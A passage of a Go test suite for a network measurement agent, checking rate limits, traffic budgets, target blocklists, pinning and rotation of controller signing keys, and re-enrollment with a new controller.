		return n != nil && n.ID != id && len(n.Heartbeats) >= 1
	})
	n := ctl.NodeByKey(key)
	if a.eng.Identity().PublicKeyB64() != key || len(ctl.NodeIDs()) != 1 {
		t.Fatalf("the agent changed its key or enrolled twice: %d nodes", len(ctl.NodeIDs()))
	}
	st := a.eng.Snapshot()
	if st.NodeID != n.ID || len(st.ControllerKeys) != 1 || st.ControllerKeys[0].PublicKey != ctl.PublicKey() {
		t.Errorf("state = node %s keys %+v", st.NodeID, st.ControllerKeys)
	}
	// The old plan was issued for the old node id and is gone. A plan for
	// the new id, signed with the pinned key, is accepted.
	ctl.SetPlan(n.ID, protocol.Plan{Version: "v2", Tasks: []protocol.Task{tcpTask("b", target)}})
	waitFor(t, "results under the new node id", func() bool { return len(resultsOf(ctl, n.ID, "b")) >= 1 })
}

func TestRateLimitedHonorsRetryAfter(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	startAgent(t, ctl, t.TempDir(), setup{})
	id := node(t, ctl)
	waitFor(t, "a heartbeat", func() bool { return len(ctl.Node(id).Heartbeats) >= 1 })

	ctl.SetFail(testcontroller.FailRateLimited, 2)
	time.Sleep(200 * time.Millisecond) // requests already under way
	before := ctl.Requests(protocol.PathHeartbeat)
	time.Sleep(1500 * time.Millisecond)
	// The test interval is 40 ms and the test backoff at most 80 ms: an
	// agent that ignores retry_after would have sent dozens.
	if got := ctl.Requests(protocol.PathHeartbeat) - before; got > 1 {
		t.Errorf("%d heartbeats within 1.5 s although the controller asked for 2 s of silence", got)
	}
	ctl.SetFail(testcontroller.FailNone, 0)
	count := len(ctl.Node(id).Heartbeats)
	waitFor(t, "heartbeats after the limit", func() bool { return len(ctl.Node(id).Heartbeats) > count })
}

func TestLimits(t *testing.T) {
	t.Parallel()
	t.Run("start rate of the plan", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		startAgent(t, ctl, t.TempDir(), setup{})
		id := node(t, ctl)
		var tasks []protocol.Task
		for i := 0; i < 12; i++ {
			tasks = append(tasks, tcpTask(fmt.Sprintf("t%d", i), target))
		}
		// Twelve tasks per second are due, two starts per second allowed.
		ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: tasks, Limits: protocol.PlanLimits{MaxRequestsPerSec: 2}})
		waitFor(t, "first results", func() bool { return len(ctl.Node(id).Results) >= 1 })
		start, base := time.Now(), target.Accepted.Load()
		time.Sleep(3 * time.Second)
		got, elapsed := target.Accepted.Load()-base, time.Since(start).Seconds()
		if max := int32(2*elapsed) + 3; got > max || got < 3 {
			t.Errorf("%d measurements in %.1f s under a limit of 2 per second", got, elapsed)
		}
		hb := waitHeartbeat(t, ctl, id, "skipped runs", func(hb protocol.HeartbeatRequest) bool { return hb.Metrics.MeasurementsSkip > 0 })
		if hb.State != "running" {
			t.Errorf("state = %q: a rate limit is not an exhausted budget", hb.State)
		}
	})
	t.Run("operator limit below the plan limit", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		startAgent(t, ctl, t.TempDir(), setup{flags: map[string]string{"MAX_RPS": "1", "MAX_CONCURRENT": "1"}})
		id := node(t, ctl)
		if l := ctl.Node(id).Enroll.LocalLimits; l.MaxRequestsPerSec != 1 || l.MaxConcurrent != 1 {
			t.Errorf("reported limits = %+v", l)
		}
		var tasks []protocol.Task
		for i := 0; i < 12; i++ {
			tasks = append(tasks, tcpTask(fmt.Sprintf("t%d", i), target))
		}
		// The controller grants far more than the operator allows.
		ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: tasks, Limits: protocol.PlanLimits{MaxRequestsPerSec: 500, MaxConcurrent: 500}})
		waitFor(t, "first results", func() bool { return len(ctl.Node(id).Results) >= 1 })
		start, base := time.Now(), target.Accepted.Load()
		time.Sleep(3 * time.Second)
		got, elapsed := target.Accepted.Load()-base, time.Since(start).Seconds()
		if max := int32(elapsed) + 2; got > max || got < 2 {
			t.Errorf("%d measurements in %.1f s under an operator limit of 1 per second", got, elapsed)
		}
	})
	t.Run("measurement type not allowed by the operator", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		startAgent(t, ctl, t.TempDir(), setup{flags: map[string]string{"ALLOWED_TYPES": "http,tls"}})
		id := node(t, ctl)
		ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
		waitFor(t, "the refusal report", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })
		time.Sleep(1500 * time.Millisecond)
		rs := resultsOf(ctl, id, "a")
		if len(rs) != 1 || rs[0].ErrorClass != protocol.ErrLocalLimit || target.Accepted.Load() != 0 {
			t.Errorf("results = %+v, connections = %d", rs, target.Accepted.Load())
		}
	})
}

func TestTrafficBudgetFromPersistedCounters(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	dir := t.TempDir()

	// A previous run used up the month: the counters are on disk.
	now := time.Now().UTC()
	store, err := state.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	month := time.Date(now.Year(), now.Month(), 1, 0, 0, 0, 0, time.UTC)
	if err := store.SaveState(&state.State{Traffic: state.Traffic{
		MonthStart: month, MonthBytes: 1<<20 - 100,
		DayStart: time.Date(now.Year(), now.Month(), now.Day(), 0, 0, 0, 0, time.UTC), DayBytes: 4096,
	}}); err != nil {
		t.Fatal(err)
	}
	store.Close()

	a := startAgent(t, ctl, dir, setup{flags: map[string]string{"MAX_TRAFFIC_MB_MONTH": "1"}})
	id := node(t, ctl)
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
	hb := waitHeartbeat(t, ctl, id, "state limited", func(hb protocol.HeartbeatRequest) bool {
		return hb.State == "limited" && hb.Metrics.MeasurementsSkip >= 2
	})
	if hb.Metrics.TrafficBytesMonth != 1<<20-100 || hb.Metrics.TrafficBytesDay != 4096 || hb.PlanVersion != "v1" {
		t.Errorf("heartbeat = %+v", hb)
	}
	// Skipped runs produce no results and no traffic.
	if n := target.Accepted.Load(); n != 0 {
		t.Errorf("%d measurements although the budget is used up", n)
	}
	if rs := resultsOf(ctl, id, "a"); len(rs) != 0 {
		t.Errorf("results for skipped runs: %+v", rs)
	}
	if a.eng.Stats().Total != 0 {
		t.Errorf("stats = %+v", a.eng.Stats())
	}
}

func TestBlocklist(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	one, two := modtest.Listen(t, nil), modtest.Listen(t, nil)
	a := startAgent(t, ctl, t.TempDir(), setup{})
	id := node(t, ctl)

	taskOne, taskTwo := tcpTask("one", one), tcpTask("two", two)
	taskOne.Target.Host, taskTwo.Target.Host = "one.netpulse-agent-test.org", "two.netpulse-agent-test.org"
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{taskOne, taskTwo},
		// ASN entries cannot be enforced by the agent: they block nothing,
		// open nothing and do not disturb the other entries.
		Blocklist: []string{"AS64500", "two.netpulse-agent-test.org", "asn:64501", "203.0.113.0/24"}})
	waitFor(t, "results for the open target and the block report", func() bool {
		return len(resultsOf(ctl, id, "one")) >= 3 && len(resultsOf(ctl, id, "two")) >= 1
	})
	blocked := resultsOf(ctl, id, "two")
	if len(blocked) != 1 || blocked[0].ErrorClass != protocol.ErrBlockedByPolicy || blocked[0].Success {
		t.Errorf("blocked target: %+v, want one blocked_by_policy report", blocked)
	}
	if n := two.Accepted.Load(); n != 0 {
		t.Fatalf("%d connections to a blocklisted host", n)
	}
	for _, r := range resultsOf(ctl, id, "one") {
		if !r.Success {
			t.Errorf("open target failed: %+v", r)
		}
	}
	if logs := a.logs.String(); !strings.Contains(logs, "autonomous systems") || strings.Contains(logs, "not understood") {
		t.Errorf("ASN entries: log does not show them as left to the controller:\n%s", logs)
	}

	// The blocklist also wins over the operator's exemption for loopback.
	ctl.SetPlan(id, protocol.Plan{Version: "v2", Tasks: []protocol.Task{taskOne, taskTwo}, Blocklist: []string{"127.0.0.0/8"}})
	waitHeartbeat(t, ctl, id, "plan v2", func(hb protocol.HeartbeatRequest) bool { return hb.PlanVersion == "v2" })
	time.Sleep(1200 * time.Millisecond)
	base := one.Accepted.Load()
	time.Sleep(1500 * time.Millisecond)
	if got := one.Accepted.Load(); got != base {
		t.Errorf("%d connections to an address inside a blocklisted network", got-base)
	}
	if two.Accepted.Load() != 0 {
		t.Error("connection to the second target under a blocklist that covers it")
	}

	// A plan without the entries lifts the block.
	ctl.SetPlan(id, protocol.Plan{Version: "v3", Tasks: []protocol.Task{taskOne, taskTwo}})
	waitFor(t, "the second target once the block is lifted", func() bool { return two.Accepted.Load() >= 1 })
}

func TestPinnedControllerKeyFromConfiguration(t *testing.T) {
	t.Parallel()
	t.Run("the configured key wins over what the controller announces", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		pub, _, _ := ed25519.GenerateKey(rand.Reader)
		ctl.SetEnrollKeys([]protocol.ControllerKey{{KeyID: "announced", PublicKey: protocol.EncodePublicKey(pub)}})
		a := startAgent(t, ctl, t.TempDir(), setup{flags: map[string]string{"CONTROLLER_KEY": ctl.PublicKey()}})
		id := node(t, ctl)
		ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
		waitFor(t, "results", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })
		if st := a.eng.Snapshot(); !st.KeysFromConfig || len(st.ControllerKeys) != 1 || st.ControllerKeys[0].PublicKey != ctl.PublicKey() {
			t.Errorf("pinned keys = %+v", st.ControllerKeys)
		}
	})
	t.Run("a controller with another key is not believed", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		pub, _, _ := ed25519.GenerateKey(rand.Reader)
		a := startAgent(t, ctl, t.TempDir(), setup{flags: map[string]string{"CONTROLLER_KEY": protocol.EncodePublicKey(pub)}})
		id := node(t, ctl)
		ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
		// Not even its answers count: the enrollment never completes, and
		// nothing it says is used.
		waitFor(t, "several refused enrollment answers", func() bool { return ctl.Requests(protocol.PathEnroll) >= 3 })
		time.Sleep(500 * time.Millisecond)
		if n := target.Accepted.Load(); n != 0 {
			t.Errorf("%d measurements from a plan signed with a key the operator did not pin", n)
		}
		if st := a.eng.Snapshot(); st.NodeID != "" || len(ctl.Node(id).Heartbeats) != 0 || ctl.Node(id).PlanFetches != 0 {
			t.Errorf("the agent took the answer of a controller with another key: node %q", st.NodeID)
		}
		if !strings.Contains(a.logs.String(), "not signed by a pinned controller key") {
			t.Error("the log does not say why")
		}
	})
}

func TestControllerKeyRotation(t *testing.T) {
	t.Parallel()
	signedBy := func(ctl *testcontroller.Controller, priv ed25519.PrivateKey, keyID, id, version string, tasks ...protocol.Task) protocol.SignedPlan {
		now := ctl.Now()
		return testcontroller.SignWith(priv, keyID, protocol.Plan{
			Version: version, NodeID: id, IssuedAt: now, ExpiresAt: now.Add(time.Hour), Tasks: tasks,
		})
	}
	hasKey := func(st *state.State, pub string) bool {
		for _, k := range st.ControllerKeys {
			if k.PublicKey == pub {
				return true
			}
		}
		return false
	}

	t.Run("a plan with an unknown key id fetches the key list once", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		a := startAgent(t, ctl, t.TempDir(), setup{})
		id := node(t, ctl)
		pub, priv, _ := ed25519.GenerateKey(rand.Reader)
		newKey := protocol.ControllerKey{KeyID: "k2", PublicKey: protocol.EncodePublicKey(pub)}
		ctl.SetEnrollKeys([]protocol.ControllerKey{{KeyID: ctl.KeyID, PublicKey: ctl.PublicKey()}, newKey})
		ctl.SetSignedPlan(id, "v1", signedBy(ctl, priv, "k2", id, "v1", tcpTask("a", target)))
		waitHeartbeat(t, ctl, id, "the plan signed with the rotated key", func(hb protocol.HeartbeatRequest) bool { return hb.PlanVersion == "v1" })
		st := a.eng.Snapshot()
		if !hasKey(st, newKey.PublicKey) || !hasKey(st, ctl.PublicKey()) || len(st.ControllerKeys) != 2 {
			t.Errorf("pinned keys after the rotation = %+v, want the old and the new key", st.ControllerKeys)
		}
		if n := ctl.Requests(protocol.PathControllerKey); n != 1 {
			t.Errorf("%d requests for the key list, want 1", n)
		}
		// The old key keeps working.
		ctl.SetPlan(id, protocol.Plan{Version: "v2", Tasks: []protocol.Task{tcpTask("a", target)}})
		waitHeartbeat(t, ctl, id, "a plan signed with the old key", func(hb protocol.HeartbeatRequest) bool { return hb.PlanVersion == "v2" })
	})

	t.Run("a key the controller does not announce stays unknown", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		a := startAgent(t, ctl, t.TempDir(), setup{})
		id := node(t, ctl)
		_, priv, _ := ed25519.GenerateKey(rand.Reader)
		ctl.SetSignedPlan(id, "v1", signedBy(ctl, priv, "foreign", id, "v1", tcpTask("a", target)))
		waitFor(t, "several fetches of the refused plan", func() bool { return ctl.Node(id).PlanFetches >= 4 })
		if n := ctl.Requests(protocol.PathControllerKey); n != 1 {
			t.Errorf("%d requests for the key list, want 1 (rate limited)", n)
		}
		if st := a.eng.Snapshot(); len(st.ControllerKeys) != 1 || lastHeartbeat(ctl, id).PlanVersion != "" {
			t.Errorf("keys %+v, plan %q", st.ControllerKeys, lastHeartbeat(ctl, id).PlanVersion)
		}
		if n := target.Accepted.Load(); n != 0 {
			t.Errorf("%d measurements from a plan signed with a key nobody announced", n)
		}
	})

	t.Run("the key list is fetched periodically", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		a := startAgent(t, ctl, t.TempDir(), setup{knobs: func(k *engine.TestKnobs) { k.KeyRefreshEvery = 100 * time.Millisecond }})
		node(t, ctl)
		pub, _, _ := ed25519.GenerateKey(rand.Reader)
		newKey := protocol.ControllerKey{KeyID: "k3", PublicKey: protocol.EncodePublicKey(pub)}
		// The old key disappears from the list: it stays pinned anyway.
		ctl.SetEnrollKeys([]protocol.ControllerKey{newKey})
		waitFor(t, "the announced key pinned", func() bool { return hasKey(a.eng.Snapshot(), newKey.PublicKey) })
		if !hasKey(a.eng.Snapshot(), ctl.PublicKey()) {
			t.Error("the key that is no longer announced was unpinned")
		}
	})

	for _, tc := range []struct {
		name string
		mode testcontroller.KeyListMode
	}{
		{"an unsigned key list pins nothing", testcontroller.KeyListUnsigned},
		{"a key list signed by an unpinned key pins nothing", testcontroller.KeyListForeign},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			ctl := testcontroller.New()
			defer ctl.Close()
			a := startAgent(t, ctl, t.TempDir(), setup{knobs: func(k *engine.TestKnobs) { k.KeyRefreshEvery = 100 * time.Millisecond }})
			node(t, ctl)
			ctl.SetKeyListMode(tc.mode)
			pub, _, _ := ed25519.GenerateKey(rand.Reader)
			ctl.SetEnrollKeys([]protocol.ControllerKey{{KeyID: ctl.KeyID, PublicKey: ctl.PublicKey()}, {KeyID: "k4", PublicKey: protocol.EncodePublicKey(pub)}})
			waitFor(t, "several key list fetches", func() bool { return ctl.Requests(protocol.PathControllerKey) >= 3 })
			if st := a.eng.Snapshot(); len(st.ControllerKeys) != 1 || st.ControllerKeys[0].PublicKey != ctl.PublicKey() {
				t.Errorf("pinned keys = %+v, want only the enrollment key", st.ControllerKeys)
			}
		})
	}

	t.Run("keys from the configuration are not extended from the network", func(t *testing.T) {
		t.Parallel()
		ctl := testcontroller.New()
		defer ctl.Close()
		target := modtest.Listen(t, nil)
		a := startAgent(t, ctl, t.TempDir(), setup{
			flags: map[string]string{"CONTROLLER_KEY": ctl.PublicKey()},
			knobs: func(k *engine.TestKnobs) { k.KeyRefreshEvery = 100 * time.Millisecond },
		})
		id := node(t, ctl)
		pub, priv, _ := ed25519.GenerateKey(rand.Reader)
		ctl.SetEnrollKeys([]protocol.ControllerKey{{KeyID: "k2", PublicKey: protocol.EncodePublicKey(pub)}})
		ctl.SetSignedPlan(id, "v1", signedBy(ctl, priv, "k2", id, "v1", tcpTask("a", target)))
		waitHeartbeat(t, ctl, id, "the refusal", func(hb protocol.HeartbeatRequest) bool {
			return strings.Contains(hb.Metrics.LastError, "plan refused")
		})
		time.Sleep(500 * time.Millisecond)
		if st := a.eng.Snapshot(); len(st.ControllerKeys) != 1 || st.ControllerKeys[0].PublicKey != ctl.PublicKey() {
			t.Errorf("pinned keys = %+v", st.ControllerKeys)
		}
		if n := ctl.Requests(protocol.PathControllerKey); n != 0 {
			t.Errorf("%d requests for the key list with a configured key", n)
		}
		if n := target.Accepted.Load(); n != 0 {
			t.Errorf("%d measurements from a plan signed with an unpinned key", n)
		}
	})
}

func TestControllerChangeEnrollsAgainWithTheSameKey(t *testing.T) {
	t.Parallel()
	first, second := testcontroller.New(), testcontroller.New()
	defer first.Close()
	defer second.Close()
	target := modtest.Listen(t, nil)
	dir := t.TempDir()
	a := startAgent(t, first, dir, setup{})
	id := node(t, first)
	first.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
	waitFor(t, "a result at the first controller", func() bool { return len(resultsOf(first, id, "a")) >= 1 })
	key := a.eng.Identity().PublicKeyB64()
	a.stop()

	b := startAgent(t, second, dir, setup{})
	id2 := node(t, second)
	if n := second.Node(id2); n.PublicKey != key {
		t.Fatal("the agent enrolled at the new controller with another key")
	}
	// The controller records the node before the agent has stored the
	// controller keys of the enrollment response.
	waitFor(t, "the keys of the new controller in the state", func() bool {
		st := b.eng.Snapshot()
		return st.Controller == second.URL && len(st.ControllerKeys) == 1 && st.ControllerKeys[0].PublicKey == second.PublicKey()
	})
	if !strings.Contains(b.logs.String(), "the controller changed") {
		t.Error("the change of controller is not in the log")
	}
	// The plan of the first controller is not executed for the second.
	base := target.Accepted.Load()
	time.Sleep(1500 * time.Millisecond)
	if got := target.Accepted.Load(); got != base {
		t.Errorf("%d measurements from the plan of the previous controller", got-base)
	}
	second.SetPlan(id2, protocol.Plan{Version: "s1", Tasks: []protocol.Task{tcpTask("b", target)}})
	waitFor(t, "a result at the second controller", func() bool { return len(resultsOf(second, id2, "b")) >= 1 })
}

func TestSecondAgentOnTheSameStateDirIsRefused(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	dir := t.TempDir()
	startAgent(t, ctl, dir, setup{})
	cfg, err := config.Load(config.Input{Flags: map[string]string{"CONTROLLER": ctl.URL, "ALLOW_INSECURE_CONTROLLER": "1", "STATE_DIR": dir}, File: emptyFile(t)})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := engine.New(engine.Options{Config: cfg, Version: "test"}); err == nil {
		t.Fatal("a second agent started on a state directory that is in use")
	}
}
